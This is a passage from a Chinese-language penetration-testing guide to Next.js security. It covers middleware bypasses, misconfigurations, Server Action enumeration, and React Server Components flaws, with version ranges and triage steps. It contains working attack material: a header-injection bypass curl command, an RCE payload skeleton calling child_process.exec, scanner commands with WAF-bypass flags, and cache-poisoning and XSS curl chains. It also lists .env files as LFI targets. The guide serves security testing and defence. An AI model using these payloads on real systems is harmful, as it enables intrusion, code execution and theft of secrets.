- 仅给模块加标记不够；共享模块本身不应包含秘密。

---

# 0x06 middleware 与鉴权绕过

## 6.1 middleware.ts / middleware.js

### 6.1.1 机制

**位置**：项目根目录或 `src/` 下。

**用途**：在请求被处理前，在服务端 serverless 函数中执行代码，用于鉴权、重定向或修改响应。

**执行流程：**

1. **进入请求**：middleware 拦截请求。
2. **处理**：按请求执行操作（如检查鉴权）。
3. **修改响应**：可以修改响应，或把控制权交给下一个处理器。

**用例：**

- 重定向未认证用户。
- 添加自定义头。
- 记录请求日志。

### 6.1.2 示例配置

```typescript
// middleware.ts
import { NextResponse } from "next/server"
import type { NextRequest } from "next/server"

export function middleware(req: NextRequest) {
  const url = req.nextUrl.clone()
  if (!req.cookies.has("token")) {
    url.pathname = "/login"
    return NextResponse.redirect(url)
  }
  return NextResponse.next()
}

export const config = {
  matcher: ["/protected/:path*"],
}
```

### 6.1.3 条件与失败场景

- `config.matcher` 决定 middleware 覆盖哪些路径；未匹配的路径不会经过鉴权。
- middleware 只是在路由前执行的一段逻辑，不是强制安全边界；页面或 handler 内部的授权仍是最终依据（见 6.2、6.3）。
- 示例只检查 `token` cookie 是否存在；不校验 token 有效性与权限（基于机制推导）。

## 6.2 CVE-2025-29927：x-middleware-subrequest 绕过

### 6.2.1 机制

如果授权只在 middleware 中实施，受影响的 Next.js 版本可以通过注入 `x-middleware-subrequest` 头绕过：框架会跳过 middleware 递归并返回受保护页面。<sup>[5]</sup> 源文列出的版本写法为 `<12.3.5 / 13.5.9 / 14.2.25 / 15.2.3`；这些是各分支修复版本，低于对应分支修复版本者受影响。受影响最早版本为 11.1.4（Nuclei 模板将范围概括为 11.1.4–15.2.2）；11.x 没有对应修复版本，只能按公告封禁 `x-middleware-subrequest` 头。<sup>[5][23]</sup>

### 6.2.2 怎么用

- 基线行为通常是 307 重定向到登录路由，如 `/api/auth/signin`。
- 发送一个较长的 `x-middleware-subrequest` 值（重复 `middleware` 以命中 `MAX_RECURSION_DEPTH`），把响应翻转为 200：

```bash
curl -i "http://target/docs" \
  -H "x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware"
```

- 由于已认证页面会拉取大量子资源，应对每个请求都加上该头（例如 Burp Match/Replace，匹配串留空），避免静态资源被重定向。

ProjectDiscovery 的 Nuclei middleware 模板会比较正常重定向/重写响应与携带 `x-middleware-subrequest` 的请求。对受保护路由运行，然后检查成对响应；状态变化但没有受保护数据不足以证明访问成功。<sup>[23]</sup>

```bash
nuclei -u https://target.example -t http/cves/2025/CVE-2025-29927.yaml
```

### 6.2.3 条件与失败场景

- 前提：授权只在 middleware 中实施；目标版本受影响；正常请求确实被 middleware 保护。
- 若页面或 handler 内部还有独立的会话/权限检查，绕过 middleware 只能拿到登录页或空壳，不能访问受保护数据。
- Nuclei 模板只提示状态差异；必须验证响应中出现受保护页面的内容或 props。
- 版本下界与分支列表见 6.2.1。<sup>[5][23]</sup>

## 6.3 备用页面 URL 的 middleware 覆盖缺口

### 6.3.1 机制

Next.js 可以把数据与预取 URL 路由到与 HTML URL 相同的页面。如果 middleware 或 proxy 是唯一的授权检查，应在无会话状态下对比这些形式。正常 URL 重定向或返回 `401/403`，而某个变体返回包含受保护页面 props 或 RSC 数据的 `200`，才确认绕过；仅状态码不同不算。<sup>[16][17][18][19]</sup>

### 6.3.2 怎么用

- **App Router**：在浏览器记录一次 segment-prefetch 请求，然后无 Cookie 重放其 `.rsc` 或 `.segments/...segment.rsc` URL。同一个受保护页面可能通过传输 URL 到达，而 matcher 只覆盖其 HTML 路径。原问题在 15.5.16 与 16.2.5 修复，但使用 Turbopack 的 `middleware.ts` 构建还需要 15.5.18 与 16.2.6 的后续修复。<sup>[16][17]</sup>
- **带 `i18n` 的 Pages Router**：从页面的 `__NEXT_DATA__` 脚本获取 `buildId`。对 `/account`，比较正常路由与**不带 locale 前缀**的 `/_next/data/<buildId>/account.json`。受影响的 middleware matcher 可能跳过无 locale 的 JSON URL，而页面仍返回服务端渲染的 `pageProps`。<sup>[18]</sup>
- **动态路由（白盒或已观察流量）**：当路由授权依赖 middleware 匹配可见路径时，比较 middleware 看到的路径与页面实际消费的动态参数。受影响版本接受外部提供的 query 参数编码，可以在不改变可见路径的情况下改变解析后的路由参数。先用测试者拥有的无害资源确认，再在页面或 handler 中实施授权。<sup>[19]</sup>

### 6.3.3 条件与失败场景

- 前提：middleware/proxy 是唯一授权点；matcher 只覆盖 HTML 路径，未覆盖数据/prefetch 变体。
- 200 响应必须包含受保护页面的 props 或 RSC 数据；只看到 200 状态码可能是登录页、默认页或错误页。
- 修复版本按各分支公告核对；不同构建方式（Turbopack）需要额外补丁。
- **受影响范围**：App Router segment-prefetch `>=15.2.0 <15.5.16`、`>=16.0.0 <16.2.5`（Turbopack 构建到 `15.5.18`、`16.2.6`）<sup>[16][17]</sup>；i18n Pages Router `>=12.2.0 <15.5.16`、`>=16.0.0 <16.2.5`<sup>[18]</sup>；动态路由参数注入 `>=15.4.0 <15.5.16`、`>=16.0.0 <16.2.5`<sup>[19]</sup>。

## 6.4 数据头改变 middleware 重定向响应

### 6.4.1 机制

对受影响的 Next.js 部署，`x-nextjs-data: 1` 可以把 middleware/proxy 重定向的 `Location` 替换为内部 `x-nextjs-redirect` 头。

### 6.4.2 怎么用

用一个唯一的 cache-busting URL，比较同一重定向在带与不带该头时的响应。若共享缓存把该头诱导的 3xx 响应存到正常 URL 下，后续浏览器请求会收到无法跟随的重定向。只有同时确认响应头差异与缓存命中，才能视为缓存投毒。<sup>[22]</sup>

### 6.4.3 条件与失败场景

- 前提：middleware/proxy 产生重定向；响应可被共享缓存保存；缓存键不区分该头。
- **受影响范围**：`>=12.2.0 <15.5.16` 与 `>=16.0.0 <16.2.5`<sup>[22]</sup>。
- 仅看到 `x-nextjs-redirect` 头不等于投毒成功；必须验证缓存命中与后续受害者请求。
- 测试后应清理缓存，避免影响其他用户。

---

# 0x07 next.config.js 配置风险与关键文件

`next.config.js` 位于项目根目录，用于配置 Next.js 行为：启用或禁用特性、定制 webpack、设置环境变量与安全设置。以下按配置面拆分。

## 7.1 安全响应头

### 7.1.1 机制

安全响应头指示浏览器如何处理内容，用于缓解 XSS、点击劫持与 MIME 嗅探等问题。常见头包括：

- Content Security Policy（CSP）
- X-Frame-Options
- X-Content-Type-Options
- Strict-Transport-Security（HSTS）
- Referrer Policy

### 7.1.2 示例

```javascript
// next.config.js

module.exports = {
  async headers() {
    return [
      {
        source: "/(.*)", // Apply to all routes
        headers: [
          {
            key: "X-Frame-Options",
            value: "DENY",
          },
          {
            key: "Content-Security-Policy",
            value:
              "default-src *; script-src 'self' 'unsafe-inline' 'unsafe-eval';",
          },
          {
            key: "X-Content-Type-Options",
            value: "nosniff",
          },
          {
            key: "Strict-Transport-Security",
            value: "max-age=63072000; includeSubDomains; preload", // Enforces HTTPS
          },
          {
            key: "Referrer-Policy",
            value: "no-referrer", // Completely hides referrer
          },
          // Additional headers...
        ],
      },
    ]
  },
}
```

### 7.1.3 条件与失败场景

- 该示例中的 CSP 为 `default-src *; script-src 'self' 'unsafe-inline' 'unsafe-eval'`，允许任意来源、内联脚本与 `eval`，不能作为加固范例；应改为按实际资源收窄的来源白名单（基于机制推导）。
- `X-Frame-Options: DENY`、`nosniff`、HSTS 与 `Referrer-Policy` 的价值取决于应用实际的外链、混合内容与部署域名。
- 响应头只对匹配的 `source` 生效；需核对覆盖范围。

## 7.2 图片优化 remotePatterns

### 7.2.1 机制

Next.js 会优化远程图片，但过宽的来源模式会让攻击者诱导优化器抓取非预期 URL。应尽量收窄 `remotePatterns`。<sup>[15]</sup>

### 7.2.2 错误配置示例

```javascript
// next.config.js

module.exports = {
  images: {
    remotePatterns: [{ hostname: "**" }], // Overly broad: any hostname/protocol/path
  },
}
```

### 7.2.3 问题与利用条件

- **省略限制的 `hostname: "**"`**：允许从任意外部来源优化，而不是约束协议、主机、路径与查询串。
- 类似风险模式：允许一个**任何用户都能上传内容**的域名（例如 `raw.githubusercontent.com`），却不限制 pathname。
- 视应用接收图片 URL 的方式，攻击者可能消耗优化器带宽、让服务器抓取非预期资源，或展示误导性内容。应把优化器视为服务端请求面，并测试实际允许的模式。

## 7.3 next.config.js env 暴露敏感变量

### 7.3.1 机制

`next.config.js` 的 `env` 键用于把变量注入构建。问题在于：声明在该键下的值无论名字如何都会进入 JavaScript bundle；而从进程或 `.env` 文件正常加载的变量，只有 `NEXT_PUBLIC_` 前缀才会进入浏览器 bundle。<sup>[14]</sup>

### 7.3.2 错误配置示例

```javascript
// next.config.js

module.exports = {
  env: {
    SECRET_API_KEY: process.env.SECRET_API_KEY, // Exposed: next.config.js env values enter the JS bundle
    NEXT_PUBLIC_API_URL: process.env.NEXT_PUBLIC_API_URL,
  },
}
```

### 7.3.3 问题与利用条件

- **`SECRET_API_KEY`**：值声明在 `next.config.js` 的 `env` 键下，会无条件进入 JavaScript bundle。
- 攻击者可以通过检查客户端代码或网络请求获取泄露的变量，进而未授权访问 API、数据库或其他服务。
- 检测：在客户端 JS/source map 中搜索变量名与值（基于机制推导）。

## 7.4 开放重定向

### 7.4.1 机制

应用内的 URL 重定向与重写如果直接使用用户输入，可能引入开放重定向。

### 7.4.2 错误配置示例

```javascript
// app/redirect/route.js
import { NextResponse } from "next/server"

export function GET(request) {
  const destination = request.nextUrl.searchParams.get("url")
  return NextResponse.redirect(destination) // Vulnerable: no destination allowlist
}
```

### 7.4.3 问题与利用条件

- **动态目标**：允许用户指定任意 URL，形成开放重定向。
- **信任用户输入**：未校验就跳转到用户提供的 URL，可能导致钓鱼、恶意软件分发或凭据窃取。
- 攻击者可构造看似来自目标域的 URL，把用户重定向到恶意站点，例如：

```bash
https://yourdomain.com/redirect?url=https://malicious-site.com
```

- 信任原域名的用户可能在不知情下进入有害网站。修复应对目标做 allowlist 或只允许相对路径（基于机制推导）；通用说明见 [Open Redirect](../../User%20input/Reflected%20Values/Open%20Redirect/README.md)。

## 7.5 webpack 暴露敏感模块

### 7.5.1 机制

自定义 webpack 配置如果处理不慎，可能把敏感目录暴露给客户端。

### 7.5.2 错误配置示例

```javascript
// next.config.js

module.exports = {
  webpack: (config, { isServer }) => {
    if (!isServer) {
      config.resolve.alias["@sensitive"] = path.join(__dirname, "secret-folder")
    }
    return config
  },
}
```

### 7.5.3 问题与利用条件

- **暴露敏感路径**：给敏感目录起别名并允许客户端访问，会泄露机密信息。
- **打包秘密**：敏感文件被打进客户端后，其内容可通过 source map 或检查客户端代码获取。
- 攻击者可以访问或重建应用目录结构，进而寻找并利用敏感文件或数据。该风险是条件性的；需结合实际 bundle 与 source map 验证（基于机制推导）。

## 7.6 pages/_app.js 与 pages/_document.js

### 7.6.1 机制

- **`pages/_app.js`**：覆盖默认 App 组件，用于全局状态、样式与布局。
- **`pages/_document.js`**：覆盖默认 Document，用于自定义 HTML 与 Body 标签。

### 7.6.2 示例

**`pages/_app.js`：**

```jsx
// pages/_app.js
import "../styles/globals.css"

function MyApp({ Component, pageProps }) {
  return <Component {...pageProps} />
}

export default MyApp
```

**`pages/_document.js`：**

```jsx
// pages/_document.js
import Document, { Html, Head, Main, NextScript } from "next/document"

class MyDocument extends Document {
  render() {
    return (
      <Html lang="en">
        <Head>{/* Custom fonts or meta tags */}</Head>
        <body>
          <Main />
          <NextScript />
        </body>
      </Html>
    )
  }
}

export default MyDocument
```

### 7.6.3 条件与失败场景

- `_app.js` 的用例：注入全局 CSS、添加布局包裹、集成状态管理库。
- `_document.js` 的用例：修改 `<html>`/`<body>`、添加 meta 或自定义脚本、集成第三方字体。
- `_document.js` 只在服务端渲染，不参与客户端水合；在其中注入的脚本会影响所有页面，需审查来源（基于机制推导）。

## 7.7 自定义服务器（Custom Server）

### 7.7.1 机制

Next.js 自带服务器；自定义服务器用于高级场景，例如自定义路由或集成现有后端服务。

### 7.7.2 示例

```javascript
// server.js
const express = require("express")
const next = require("next")

const dev = process.env.NODE_ENV !== "production"
const app = next({ dev })
const handle = app.getRequestHandler()

app.prepare().then(() => {
  const server = express()

  // Custom route
  server.get("/a", (req, res) => {
    return app.render(req, res, "/a")
  })

  // Default handler
  server.all("*", (req, res) => {
    return handle(req, res)
  })

  server.listen(3000, (err) => {
    if (err) throw err
    console.log("> Ready on http://localhost:3000")
  })
})
```

### 7.7.3 条件与失败场景

- 使用自定义服务器会限制部署选项，尤其是针对 Next.js 内置服务器优化的平台（如 Vercel）。
- 自定义服务器接管请求分发；middleware、重写与路由行为需在该服务器上重新验证（基于机制推导）。

## 7.8 环境变量与配置

### 7.8.1 机制

把敏感信息与配置移出代码库，通过环境变量注入。

**最佳实践：**

- **使用 `.env` 文件**：把 API key 等变量存入 `.env.local`（不纳入版本控制）。
- **安全访问变量**：用 `process.env.VARIABLE_NAME` 访问。
- **绝不在客户端暴露秘密**：敏感变量只在服务端使用。

### 7.8.2 示例

```javascript
// Server-only module: lib/data.js
import "server-only"

export function getApiKey() {
  return process.env.API_KEY
}
```

### 7.8.3 条件与失败场景

- 保持秘密不进入 `next.config.js` 的 `env` 对象，不加 `NEXT_PUBLIC_` 前缀，并且只在服务端代码中访问；`server-only` 标记有助于阻止意外客户端导入。<sup>[13][14]</sup>
- 环境变量在构建期与运行期的可见性不同；需区分构建期内联与运行时读取（基于机制推导）。

---

# 0x08 Server Actions 枚举与 RSC Flight 反序列化 RCE

## 8.1 Server Actions 的 Next-Action 哈希

### 8.1.1 机制

现代 Next.js 使用 Server Actions：函数在服务端执行，但由客户端调用。生产环境中这些调用是不透明的：所有 POST 都落到一个公共端点，靠 `Next-Action` 头中的构建相关哈希区分。

### 8.1.2 示例

```http
POST /
Next-Action: a9f8e2b4c7d1...
```

### 8.1.3 条件与失败场景

- 当 `productionBrowserSourceMaps` 开启时，压缩后的 JS chunk 包含对 `createServerReference(...)` 的调用，足以泄露结构（配合 source map）并恢复 action 哈希与原始函数名的映射。这样可以把 `Next-Action` 中观察到的哈希翻译成 `deleteUserAccount()`、`exportFinancialData()` 等具体目标。<sup>[1]</sup>
- 关闭 source map 时，哈希仍可见，但函数名恢复难度上升；哈希会随构建轮换。
- 函数名泄露本身不是漏洞，需继续测试每个 action 的授权与输入校验。

## 8.2 从压缩 JS 与 source map 提取哈希到函数名

### 8.2.1 机制

在下载的 JS chunk 中搜索 `createServerReference`，提取哈希与函数/源码符号。

### 8.2.2 提取模式

```regex
# Strict pattern for standard minification
createServerReference\)"([a-f0-9]{40,})",\w+\.callServer,void 0,\w+\.findSourceMapURL,"([^"]+)"\)

# Flexible pattern handling various minification styles
createServerReference[^\"]*"([a-f0-9]{40,})"[^\"]*"([^"]+)"\s*\)
```

- 第 1 组：Server Action 哈希（40+ 个十六进制字符）。
- 第 2 组：符号或路径，存在 source map 时可解析到原始函数。

如果脚本声明了 source map（尾部注释 `//# sourceMappingURL=<...>.map`），拉取并把符号/路径解析为原始函数名。

### 8.2.3 条件与失败场景

- 正则与压缩器/Next.js 版本相关；给出严格与宽松两种模式，实际需按 chunk 形态调整。
- 没有 source map 时只能得到符号/路径，函数名恢复受限。
- 哈希会随构建变化，字典需要按构建维护。

## 8.3 实际工作流与隐藏 action 的调用

### 8.3.1 工作流

- 浏览时被动发现：捕获带 `Next-Action` 头的请求与 JS chunk URL。
- 拉取引用的 JS bundle 与伴随的 `*.map` 文件（若存在）。
- 运行上述正则，建立哈希↔函数名字典。
- 用字典指导测试：
  - 按名称分流（如 `transferFunds`、`exportFinancialData`）。
  - 按函数名跟踪不同构建的覆盖情况（哈希会轮换）。

### 8.3.2 调用隐藏 action

拿代理中观察到的合法 POST 作为模板，把 `Next-Action` 值换成另一个已发现的 action：

```http
# Before
Next-Action: a9f8e2b4c7d1

# After
Next-Action: b7e3f9a2d8c5
```

在 Repeater 中重放，测试原本不可达 action 的授权、输入校验与业务逻辑。

### 8.3.3 条件与失败场景

- 需要至少一个合法 POST 模板与目标 action 哈希。
- 替换哈希后可能因参数结构不匹配而失败；需按目标 action 调整请求体。
- 授权测试应在自有账号与合法范围进行。

## 8.4 Burp 自动化与限制

### 8.4.1 工具

NextjsServerActionAnalyzer（Burp 扩展）把上述流程自动化：<sup>[2]</sup>

- 从代理历史挖掘 JS chunk，提取 `createServerReference(...)` 条目，并在可用时解析 source map。
- 维护可搜索的哈希↔函数名字典，并按函数名跨构建去重。
- 可以定位一个合法模板 POST，并打开已换入目标 action 哈希的 Repeater 标签页。

### 8.4.2 限制

- 需要在生产环境开启 `productionBrowserSourceMaps`，才能从 bundle/source map 恢复名称。
- 函数名泄露本身不是漏洞；应据此指导发现，并测试每个 action 的授权。

## 8.5 RSC Flight 协议反序列化 RCE（CVE-2025-55182）

### 8.5.1 机制

使用 `react-server-dom-webpack` 的 Next.js App Router 部署（无论是否显式定义 Server Actions）在 **Flight** chunk 反序列化期间存在严重的服务端原型污染。攻击者在 Flight payload 中构造 `$` 引用，可以从被污染的原型转向任意 JavaScript 执行，再转向 Node.js 进程内的 OS 命令执行。<sup>[3][4]</sup>

> 受影响版本逐条列在 8.5.5：React 包为 `19.0.0`、`19.1.0–19.1.1`、`19.2.0`（修复 `19.0.1`、`19.1.2`、`19.2.1`）；Next.js stable 为 `15.0.0–15.0.4`、`15.1.0–15.1.8`、`15.2.0–15.2.5`、`15.3.0–15.3.5`、`15.4.0–15.4.7`、`15.5.0–15.5.6`、`16.0.0–16.0.6`（修复 `15.0.5`、`15.1.9`、`15.2.6`、`15.3.6`、`15.4.8`、`15.5.7`、`16.0.7`）。`19.0.0–19.2.0` 与 `15.0.0–16.0.6` 的简写包含已修复版本，不能当作受影响范围。<sup>[4]</sup>

原型污染基础可参见 [Deserialization — NodeJS 反序列化与 Prototype Pollution](../../User%20input/Structured%20objects/Deserialization/README.md)。

### 8.5.2 攻击链

1. **原型污染原语**：设置 `"then": "$1:__proto__:then"`，让解析器在 `Object.prototype` 上写入 `then` 函数。之后处理的任何普通对象都会变成 thenable，攻击者得以影响 RSC 内部的异步控制流。
2. **重绑到全局 `Function` 构造器**：把 `_response._formData.get` 指向 `"$1:constructor:constructor"`。解析时 `object.constructor` → `Object`，`Object.constructor` → `Function`，因此后续调用 `_formData.get()` 实际执行 `Function(...)`。
3. **通过 `_prefix` 执行代码**：把 JavaScript 源码放进 `_response._prefix`。当被污染的 `_formData.get` 被调用时，框架求值 `Function(_prefix)(...)`，注入的 JS 可以运行 `require('child_process').exec()` 或任意 Node 原语。

### 8.5.3 Payload 骨架

```json
{
  "then": "$1:__proto__:then",
  "status": "resolved_model",
  "reason": -1,
  "value": "{\"then\":\"$B1337\"}",
  "_response": {
    "_prefix": "require('child_process').exec('id')",
    "_chunks": "$Q2",
    "_formData": { "get": "$1:constructor:constructor" }
  }
}
```

### 8.5.4 React Server Function 暴露面

React Server Functions（RSF）是任何包含 `'use server';` 指令的函数。绑定到这些函数的每个表单 action、mutation 或 fetch helper 都会成为 RSC Flight 端点，会反序列化攻击者提供的 payload。来自 React2Shell 评估的侦察步骤：<sup>[4]</sup>

- **静态盘点**：查找该指令，了解框架自动暴露了多少 RSF。

```bash
rg -n "'use server';" -g"*.{js,ts,jsx,tsx}" app/
```

  若环境没有 `rg`，可用 `grep -rn "'use server';" app/` 等价排查（补充）。

- **App Router 默认面**：`create-next-app` 默认启用 App Router 与 `app/` 目录，会静默地把每条路由变成 RSC 能力端点。`/_next/static/chunks/app/` 等 App Router 资产，或通过 `text/x-component` 流式返回 Flight chunk 的响应，都是强互联网指纹。
- **隐式脆弱的 RSC 部署**：React 自己的公告指出，即使没有显式 RSF，携带 RSC 运行时的应用也可能可利用；因此任何使用 `react-server-dom-*` `19.0.0`、`19.1.0–19.1.1` 或 `19.2.0` 的构建都应视为可疑；`19.0.1`、`19.1.2`、`19.2.1` 已修复。<sup>[4]</sup>
- **其他打包 RSC 的框架**：Vite RSC、Parcel RSC、React Router RSC preview、RedwoodSDK、Waku 等复用同一序列化器，在嵌入已修复的 React 构建之前继承相同的远程攻击面。

### 8.5.5 版本覆盖（React2Shell）

- `react-server-dom-webpack`、`react-server-dom-parcel`、`react-server-dom-turbopack`：**vulnerable** 于 19.0.0、19.1.0–19.1.1 与 19.2.0；**patched** 于 19.0.1、19.1.2 与 19.2.1。
- **Next.js stable**：受影响分支为 `15.0.0–15.0.4`、`15.1.0–15.1.8`、`15.2.0–15.2.5`、`15.3.0–15.3.5`、`15.4.0–15.4.7`、`15.5.0–15.5.6`、`16.0.0–16.0.6`；对应修复版本为 `15.0.5`、`15.1.9`、`15.2.6`、`15.3.6`、`15.4.8`、`15.5.7`、`16.0.7`。低于对应分支修复版本的构建都是高价值目标。<sup>[4]</sup>
- **Next.js canary**：`14.3.0-canary.77+` 也携带缺陷运行时，且当前没有已修复的 canary 版本，使这些指纹成为强利用候选。<sup>[4]</sup>

> `19.0.0–19.2.0` 与 `15.0.0–16.0.6` 是简写，均包含已修复版本（`19.0.0–19.2.0` 含 `19.0.1`、`19.1.2`；`15.0.0–16.0.6` 含 `15.0.5`、`15.1.9` 等）；逐版本范围以 8.5.5 的分支列表为准。<sup>[4]</sup>

### 8.5.6 远程检测 oracle

Assetnote 的 `react2shell-scanner` 向候选路径发送构造的 multipart Flight 请求，并观察服务端行为：<sup>[6]</sup>

- **默认模式**：执行确定性的 RCE payload（通过 `X-Action-Redirect` 反射的数学运算），证明代码执行。
- **`--safe-check` 模式**：故意把 Flight 消息构造为畸形，使已修复服务器返回 `200/400`，而脆弱目标返回包含 `E{"digest"` 子串的 `HTTP/500` 响应。`(500 + digest)` 组合是目前防守方发布的最可靠远程 oracle。
- 内置 `--waf-bypass`、`--vercel-waf-bypass`、`--windows` 开关调整 payload 布局、前置垃圾数据或替换 OS 命令，便于探测真实互联网资产。

```bash
python3 scanner.py -u https://target.tld --path /app/api/submit --safe-check
python3 scanner.py -l hosts.txt -t 20 --waf-bypass -o vulnerable.json
```

### 8.5.7 条件与失败场景

- 前提：目标暴露 RSC/Server Actions；`react-server-dom-*` 在受影响范围；端点会反序列化 Flight。
- 已打补丁或未启用 RSC 的构建不成立；WAF 可能拦截畸形 Flight。
- 默认模式会执行命令，测试应在授权环境进行；优先使用 safe-check 判定。

## 8.6 2025 年末其他 App Router 问题

### 8.6.1 RSC DoS 与源码泄露（CVE-2025-55184 / CVE-2025-67779 / CVE-2025-55183）

畸形 Flight payload 可以让 RSC 解析器进入无限循环（pre-auth DoS，影响 App Router ≥13.3），或强制序列化其他 action 的编译后 Server Function 代码（源码泄露，影响 15.0.x 及以上）。修复版本：`14.2.35`（≥13.3 与 14.x 线）、`15.0.7`、`15.1.11`、`15.2.8`、`15.3.8`、`15.4.10`、`15.5.9`、`16.0.10`；canary 线为 `15.6.0-canary.60` 与 `16.1.0-canary.19`。Pages Router 不受影响。复用正常 Server Action 路径，但流式发送带滥用 `$` 引用的 `text/x-component` body。源文判断：在 CDN 后面，挂起的连接会被缓存超时保持，使 DoS 成本很低（公告未展开此点）。<sup>[7]</sup>

- **Triage 提示**：未打补丁的目标在畸形 Flight payload 后返回 `500` 与 `E{"digest"`；已修复构建返回 `400/200`。测试任何已经在流式返回 Flight chunk 的端点（寻找 `Next-Action` 头或 `text/x-component` 响应），并用修改后的 payload 重放。
- 以上版本来自 2025-12-11 的 Next.js 公告；CVE-2025-67779 是 CVE-2025-55184 的完整修复。<sup>[7]</sup>

### 8.6.2 RSC 缓存投毒（CVE-2025-49005，App Router 15.3.0–15.3.2）

`Vary` 缺失导致 `Accept: text/x-component` 的响应被缓存，并返回给期待 HTML 的浏览器；公告将条件限定为涉及 middleware 与 redirect 的特定部署。在此条件下，一次预热请求就能用原始 RSC payload 替换页面。<sup>[8]</sup> PoC 流程：

```bash
# Prime CDN with an RSC response
curl -k -H "Accept: text/x-component" "https://target/app/dashboard" > /dev/null
# Immediately fetch without Accept (victim view)
curl -k "https://target/app/dashboard" | head
```

如果第二个响应返回 JSON Flight 数据而不是 HTML，该路由可被投毒。测试后清理缓存。

### 8.6.3 Header 反射 + RSC content-type 混淆 → 存储型/0-click SXSS

某些 App Router 部署会把入站请求头镜像到响应（常通过 `middleware.ts` / `proxy.ts`）。如果外部 CDN 缓存 RSC 变体且未安全隔离 `Vary: Rsc`，这种“低影响”反射可以变成跨用户 XSS。<sup>[9]</sup>

- 发送 `Rsc: 1` 强制**动态**路由返回 React Server Component payload 而不是 HTML。动态路由是更有价值的目标，因为它们会在 `__PAGE__` 之后反射 query 参数；预渲染路由价值较低，且常暴露 `x-nextjs-prerender`。
- 如果反射的请求头允许预先植入 `Content-Type: text/html`，Next.js 会保留攻击者的值，因为它在没有现成 `Content-Type` 时才设置默认 RSC `text/x-component` 类型。随后浏览器把 RSC payload 当作 HTML 解析，而不是惰性的 Flight 数据。
- 如果 CDN 缓存了该被污染响应，看似反射型 XSS 就变成**通过缓存投毒的存储型 XSS**。query 参数通常仍在缓存键中，因此确切的 payload URL 成为后续受害者的检索键。
- 为去掉“受害者必须打开 payload URL”的要求，可对 `/` 等高流量页面投毒，注入反射的 `Refresh: 0; https://target/path?<same-payload>` 头。`Location` 需要 `3xx` 状态，而 `Refresh` 在可缓存的 `200` 响应上生效，可以把用户弹到已被污染的 RSC 条目。<sup>[10]</sup>

快速 triage 流程：

```bash
# Stage 1: poison a dynamic route as HTML instead of text/x-component
curl -isk -H 'Rsc: 1' -H 'Content-Type: text/html' \
  'https://target.tld/account?pwn=%3Cimg%20src=x%20onerror=alert(1)%3E'

# Stage 2: poison / with a cached browser-side redirect to the same key
curl -isk -H 'Refresh: 0; https://target.tld/account?pwn=%3Cimg%20src=x%20onerror=alert(1)%3E' \
  'https://target.tld/'
```

Triage 提示：

- 对同一路由比较带与不带 `Rsc: 1` 的响应，观察 `Content-Type`、`Vary: Rsc`、`CF-Cache-Status` / `X-Cache`，以及 `__PAGE__` 之后未转义的 query 反射。对 CDN，确认 `_rsc` 仍在缓存键中，且基于头的分区遵守 `Vary`，使 RSC 与 HTML 变体不能共享条目。通用缓存测试见 [Web Cache Poisoning & Cache Deception](../../Proxies/Cache%20Poisoning%26Cache%20Deception/README.md)。<sup>[20][21]</sup>
- 同时测试动态与预渲染路由。若存在 `x-nextjs-prerender`，转向动态路径。
- Header 转发逻辑常位于 middleware/proxy matcher，且排除 `_next/static`、`_next/image`、`favicon.ico`，因此静态资产可能不暴露同一原语。<sup>[11]</sup>

---

# 0x09 信息泄露、认证与缓存策略

## 9.1 通过 LFI/下载端点读取服务端产物

### 9.1.1 机制

如果在 Next.js 应用中发现路径穿越或下载 API，应把目标指向会泄露服务端秘密与鉴权逻辑的编译产物：<sup>[5]</sup>

- `.env` / `.env.local`：会话密钥与 provider 凭据。
- `.next/routes-manifest.json` 与 `.next/build-manifest.json`：完整路由列表。
- `.next/server/pages/api/auth/[...nextauth].js`：恢复编译后的 NextAuth 配置（当 `process.env` 值未设置时，常含 fallback 密码）。
- `next.config.js` / `next.config.mjs`：审查 rewrites、redirects 与 middleware 路由。

### 9.1.2 条件与失败场景

- 前提：存在可读取任意文件的 LFI/下载端点；进程用户对目标文件有读权限。
- `.next` 通常不应由 Web 服务器直接提供；能通过 HTTP 直接访问是部署错误，需先确认可访问性（基于机制推导）。
- App Router 的编译产物位于 `.next/server/app/` 下，具体路径随路由与构建变化；先枚举再定位（基于机制推导）。

## 9.2 认证与授权

### 9.2.1 机制

常见方案：

- **基于会话的认证**：用 Cookie 管理用户会话。
- **基于令牌的认证**：用 JWT 做无状态认证。
- **第三方 provider**：用 `next-auth` 等库集成 OAuth（Google、GitHub 等）。

安全实践：

- **安全 Cookie**：设置 `HttpOnly`、`Secure`、`SameSite` 属性。
- **密码哈希**：存储前始终哈希。
- **输入校验**：校验与净化输入，防止注入。

### 9.2.2 示例

```javascript
// pages/api/login.js
import { sign } from "jsonwebtoken"
import { serialize } from "cookie"

export default async function handler(req, res) {
  const { username, password } = req.body

  // Validate user credentials
  if (username === "admin" && password === "password") {
    const token = sign({ username }, process.env.JWT_SECRET, {
      expiresIn: "1h",
    })
    res.setHeader(
      "Set-Cookie",
      serialize("auth", token, {
        path: "/",
        httpOnly: true,
        secure: true,
        sameSite: "strict",
      })
    )
    res.status(200).json({ message: "Logged in" })
  } else {
    res.status(401).json({ error: "Invalid credentials" })
  }
}
```

### 9.2.3 条件与失败场景

- 该示例是教学占位：用户名/密码硬编码为 `admin`/`password`，且只做认证、没有授权判断，不能作为生产代码。
- JWT 的签发依赖 `JWT_SECRET`；密钥泄露或过弱会导致令牌伪造。Cookie 属性与 CSRF 防护需单独配置。
- 授权必须在每个敏感操作处独立实施，不能只依赖登录状态（基于机制推导）。相关主题见 [JWT](../../User%20input/Structured%20objects/JWT/README.md) 与 [Cookies Hacking](../../User%20input/HTTP%20Headers/Cookies%20Hacking/README.md)。

## 9.3 Pages Router SSR 缓存策略范围（CVE-2024-46982）

### 9.3.1 机制

CVE-2024-46982 / GHSA-gp8f-8m3g-qvj9 涉及非动态服务端渲染的 Pages Router 路由的缓存策略选择。Advisory 排除仅使用 App Router 的应用与 Vercel 部署；受影响范围为 `>=13.5.1` 且 `<14.2.10`，13.5.x 分支在 13.5.7 修复，14.x 分支在 14.2.10 修复。<sup>[24]</sup>

### 9.3.2 判定方法

先判定实现的 router 与渲染模式，再把源站缓存策略追踪到上游 CDN 的准入与复用规则。在分配适用性之前，确认部署与已安装版本证据。通用审查不变量是：请求元数据不能把私有输出提升为共享缓存；这并不断言本 advisory 中发生了私有数据泄露。厂商建议打补丁，且没有提供推荐的 workaround。历史修复版本不是当前的支持建议。

### 9.3.3 条件与失败场景

- 仅 Pages Router 的非动态 SSR 路由相关；App Router-only 与 Vercel 部署被排除。
- 需要部署与版本证据，不能仅凭页面外观判定。
